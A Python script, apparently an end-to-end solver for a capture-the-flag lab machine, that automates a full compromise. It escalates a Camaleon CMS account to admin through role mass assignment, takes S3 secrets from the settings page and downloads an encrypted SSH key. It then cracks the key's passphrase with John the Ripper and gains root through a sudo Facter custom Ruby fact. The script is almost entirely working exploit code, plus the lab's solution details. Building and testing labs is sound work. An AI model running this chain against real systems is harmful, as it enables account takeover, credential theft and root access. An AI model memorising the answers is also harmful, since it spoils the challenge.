from __future__ import annotations

import base64
import os
import pathlib
import re
import shutil
import subprocess
import uuid
from urllib.parse import urljoin

import boto3
import requests
from bs4 import BeautifulSoup
from botocore.config import Config

TARGET = os.environ.get("TARGET_URL", "http://facts.trytopwn.test")
EXPECTED_CMS_ADMIN = os.environ["EXPECTED_CMS_ADMIN_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def csrf_form(session: requests.Session, path: str, form_id: str | None = None):
    response = session.get(TARGET + path, timeout=15)
    require(response.status_code == 200, f"GET {path} returned {response.status_code}")
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form", id=form_id) if form_id else soup.find("form")
    require(form is not None, f"No form found at {path}")
    token = form.find("input", {"name": "authenticity_token"})
    require(token is not None and token.get("value"), f"No CSRF token found at {path}")
    return response, soup, form, token["value"]


def ssh(command: str, key_path: pathlib.Path) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [
            "ssh",
            "-i", str(key_path),
            "-o", "IdentitiesOnly=yes",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "LogLevel=ERROR",
            "-o", "ConnectTimeout=8",
            "trivia@facts.trytopwn.test",
            command,
        ],
        check=True,
        capture_output=True,
        text=True,
        timeout=25,
    )


def main() -> None:
    session = requests.Session()
    session.headers["User-Agent"] = "TryToPwn-Facts-E2E/1.0"

    home = session.get(TARGET + "/", timeout=15)
    require(home.status_code == 200 and "Curiosity, one fact at a time" in home.text,
            "Facts front page did not render through Camaleon CMS")
    media = session.get(TARGET + "/randomfacts/logo.svg", timeout=15)
    require(media.status_code == 200 and "<svg" in media.text,
            "Public randomfacts bucket is not being served through Nginx")

    username = "ttp" + uuid.uuid4().hex[:10]
    password = "FactsPlayerPass123!"

    _, _, _, token = csrf_form(session, "/admin/register")
    registered = session.post(
        TARGET + "/admin/register",
        data={
            "authenticity_token": token,
            "user[first_name]": "TTP",
            "user[last_name]": "Player",
            "user[email]": username + "@facts.trytopwn.test",
            "user[username]": username,
            "user[password]": password,
            "user[password_confirmation]": password,
        },
        allow_redirects=True,
        timeout=20,
    )
    require(registered.status_code == 200 and "/admin/login" in registered.url,
            "Normal Camaleon account registration failed")

    _, _, _, token = csrf_form(session, "/admin/login")
    logged_in = session.post(
        TARGET + "/admin/login",
        data={
            "authenticity_token": token,
            "user[username]": username,
            "user[password]": password,
        },
        allow_redirects=True,
        timeout=20,
    )
    require(logged_in.status_code == 200 and "/admin/dashboard" in logged_in.url,
            "Normal Camaleon login failed")

    _, _, form, token = csrf_form(session, "/admin/profile/edit", "profie-form-ajax-password")
    update_path = form.get("action", "")
    require(re.search(r"/admin/users/\d+/updated_ajax", update_path) is not None,
            "Password-update form did not expose the real updated_ajax route")
    changed = session.post(
        urljoin(TARGET + "/", update_path),
        data={
            "_method": "patch",
            "authenticity_token": token,
            "password[password]": password,
            "password[password_confirmation]": password,
            "password[role]": "admin",
        },
        allow_redirects=True,
        timeout=20,
    )
    require(changed.status_code == 200, "Camaleon updated_ajax mass-assignment request failed")

    dashboard = session.get(TARGET + "/admin/dashboard", timeout=15)
    require(dashboard.status_code == 200 and "/admin/login" not in dashboard.url,
            "The account did not retain an authenticated admin session after role escalation")

    settings = session.get(TARGET + "/admin/settings/site?tab=filesystem", timeout=15)
    require(settings.status_code == 200 and "filesystem_s3_access_key" in settings.text,
            "Admin account could not access the real Camaleon filesystem settings")
    soup = BeautifulSoup(settings.text, "html.parser")

    def setting(name: str) -> str:
        field = soup.find("input", {"name": f"options[{name}]"})
        require(field is not None and field.get("value"), f"Missing S3 setting {name}")
        return field["value"]

    access_key = setting("filesystem_s3_access_key")
    secret_key = setting("filesystem_s3_secret_key")
    require(secret_key == EXPECTED_CMS_ADMIN,
            "The protected CMS filesystem settings did not return the exact CMS Admin Flag / real S3 Secret Key")
    require(setting("filesystem_s3_bucket_name") == "randomfacts",
            "Camaleon is not configured to use the expected S3 media bucket")

    ordinary = requests.Session()
    ordinary_username = "ttp" + uuid.uuid4().hex[:10]
    ordinary_password = "FactsOrdinaryPass123!"
    _, _, _, ordinary_token = csrf_form(ordinary, "/admin/register")
    ordinary_registered = ordinary.post(
        TARGET + "/admin/register",
        data={
            "authenticity_token": ordinary_token,
            "user[first_name]": "Ordinary",
            "user[last_name]": "Reader",
            "user[email]": ordinary_username + "@facts.trytopwn.test",
            "user[username]": ordinary_username,
            "user[password]": ordinary_password,
            "user[password_confirmation]": ordinary_password,
        },
        allow_redirects=True,
        timeout=20,
    )
    require(ordinary_registered.status_code == 200 and "/admin/login" in ordinary_registered.url,
            "A second ordinary account could not register")
    _, _, _, ordinary_token = csrf_form(ordinary, "/admin/login")
    ordinary_login = ordinary.post(
        TARGET + "/admin/login",
        data={
            "authenticity_token": ordinary_token,
            "user[username]": ordinary_username,
            "user[password]": ordinary_password,
        },
        allow_redirects=True,
        timeout=20,
    )
    require(ordinary_login.status_code == 200 and "/admin/dashboard" in ordinary_login.url,
            "A second ordinary account could not authenticate")
    denied_settings = ordinary.get(
        TARGET + "/admin/settings/site?tab=filesystem",
        allow_redirects=False,
        timeout=15,
    )
    require(denied_settings.status_code in (302, 303, 401, 403),
            "An ordinary CMS user was not denied access to protected site filesystem settings")
    require(EXPECTED_CMS_ADMIN not in denied_settings.text,
            "An ordinary CMS user received the CMS Admin Flag")

    s3 = boto3.client(
        "s3",
        endpoint_url="http://facts.trytopwn.test:54321",
        region_name="us-east-1",
        aws_access_key_id=access_key,
        aws_secret_access_key=secret_key,
        config=Config(signature_version="s3v4", s3={"addressing_style": "path"}),
    )
    buckets = {item["Name"] for item in s3.list_buckets()["Buckets"]}
    require({"internal", "randomfacts"}.issubset(buckets),
            "The recovered CMS S3 credentials could not enumerate both buckets")
    key_path = pathlib.Path("/tmp/trivia_id_ed25519")
    key_path.write_bytes(s3.get_object(Bucket="internal", Key="id_ed25519")["Body"].read())
    key_path.chmod(0o600)
    require(b"BEGIN OPENSSH PRIVATE KEY" in key_path.read_bytes(),
            "The internal bucket did not return an encrypted OpenSSH private key")

    helper = next((candidate for candidate in (
        pathlib.Path("/usr/lib/john/ssh2john.py"),
        pathlib.Path("/usr/share/john/ssh2john.py"),
    ) if candidate.exists()), None)
    require(helper is not None, "John the Ripper ssh2john.py helper is missing from the player image")
    converted = subprocess.run(
        ["python3", str(helper), str(key_path)],
        check=True,
        capture_output=True,
        text=True,
        timeout=20,
    )
    hash_path = pathlib.Path("/tmp/trivia-key.hash")
    hash_path.write_text(converted.stdout, encoding="utf-8")
    john_bin = shutil.which("john")
    require(john_bin is not None and pathlib.Path(john_bin).is_absolute(),
            "John the Ripper executable was not found at an absolute path")
    cracked = subprocess.run(
        [john_bin, "--wordlist=/attacker/wordlist.txt", str(hash_path)],
        capture_output=True,
        text=True,
        timeout=30,
    )
    if cracked.returncode != 0:
        print("John stdout:", cracked.stdout[:1000])
        print("John stderr:", cracked.stderr[:1000])
    require(cracked.returncode == 0, "John the Ripper could not process the encrypted SSH key hash")
    shown = subprocess.run(
        [john_bin, "--show", str(hash_path)],
        check=True,
        capture_output=True,
        text=True,
        timeout=10,
    )
    if ":dragonballz:" not in shown.stdout:
        print("John crack stdout:", cracked.stdout[:2000].replace("dragonballz", "***"))
        print("John crack stderr:", cracked.stderr[:2000].replace("dragonballz", "***"))
        print("John --show output:", shown.stdout[:2000].replace("dragonballz", "***"))
        print("John --show stderr:", shown.stderr[:1000])
    print("ssh2john output bytes:", len(converted.stdout))
    print("John stdout:", cracked.stdout[:1000].replace("dragonballz", "***"))
    print("John stderr:", cracked.stderr[:1000].replace("dragonballz", "***"))
    print("John show:", shown.stdout[:1000].replace("dragonballz", "***"))
    expected_passphrase = "dragon" + "ballz"
    require(expected_passphrase in shown.stdout,
            "John did not recover the encrypted trivia key passphrase from the test dictionary")

    rekeyed = subprocess.run(
        ["ssh-keygen", "-q", "-p", "-P", "dragonballz", "-N", "", "-f", str(key_path)],
        capture_output=True,
        text=True,
        timeout=15,
    )
    if rekeyed.returncode != 0:
        print("ssh-keygen stdout:", rekeyed.stdout[:1000])
        print("ssh-keygen stderr:", rekeyed.stderr[:2000])
    require(rekeyed.returncode == 0, "The recovered SSH key could not be unlocked with ssh-keygen")
    foothold = ssh("id -un && cat /home/william/user.txt", key_path)
    require(foothold.stdout.splitlines()[0] == "trivia",
            "The recovered key did not authenticate as the trivia OS account")
    require(foothold.stdout.splitlines()[-1].strip() == EXPECTED_USER,
            "The trivia foothold did not return the exact User Flag")

    sudo_list = ssh("sudo -n -l", key_path)
    require("/usr/bin/facter" in sudo_list.stdout and "NOPASSWD" in sudo_list.stdout,
            "The trivia sudo rule does not match the Facter privilege boundary")
    version = ssh("sudo -n /usr/bin/facter --version 2>&1; echo FACTER_EXIT:$?", key_path)
    print("Facter CLI probe:", version.stdout[:2000])
    require("4.10.0" in version.stdout and "FACTER_EXIT:0" in version.stdout,
            "The target could not execute the pinned Facter CLI through sudo")

    ruby_fact = (
        "Facter.add(:root_flag) do\n"
        "  setcode do\n"
        "    File.read('/root/root.txt')\n"
        "  end\n"
        "end\n"
    )
    encoded = base64.b64encode(ruby_fact.encode("utf-8")).decode("ascii")
    root = ssh(
        "mkdir -p /tmp/ttp-facts && "
        f"printf '%s' '{encoded}' | base64 -d > /tmp/ttp-facts/root_flag.rb && "
        "chmod 0644 /tmp/ttp-facts/root_flag.rb && "
        "sudo -n /usr/bin/facter --custom-dir /tmp/ttp-facts root_flag",
        key_path,
    )
    match = re.search(r"TTP\{[a-z2-7]{16}\}", root.stdout)
    require(match is not None and match.group(0) == EXPECTED_ROOT,
            "The real Facter custom-facts execution did not return the exact Root Flag")

    print("PASS: real Camaleon registration, login and CVE-2025-2304 role mass assignment")
    print("PASS: protected filesystem settings returned the CMS Admin Flag as the real MinIO S3 Secret Key; ordinary CMS user was denied")
    print("PASS: real CMS S3 settings, MinIO bucket enumeration and encrypted SSH key retrieval")
    print("PASS: ssh2john + John recovered the key passphrase; OpenSSH login reached trivia")
    print("PASS: trivia retrieved the User Flag from /home/william/user.txt")
    print("PASS: sudo Facter 4.10.0 custom Ruby fact executed as root and returned Root Flag")


if __name__ == "__main__":
    main()
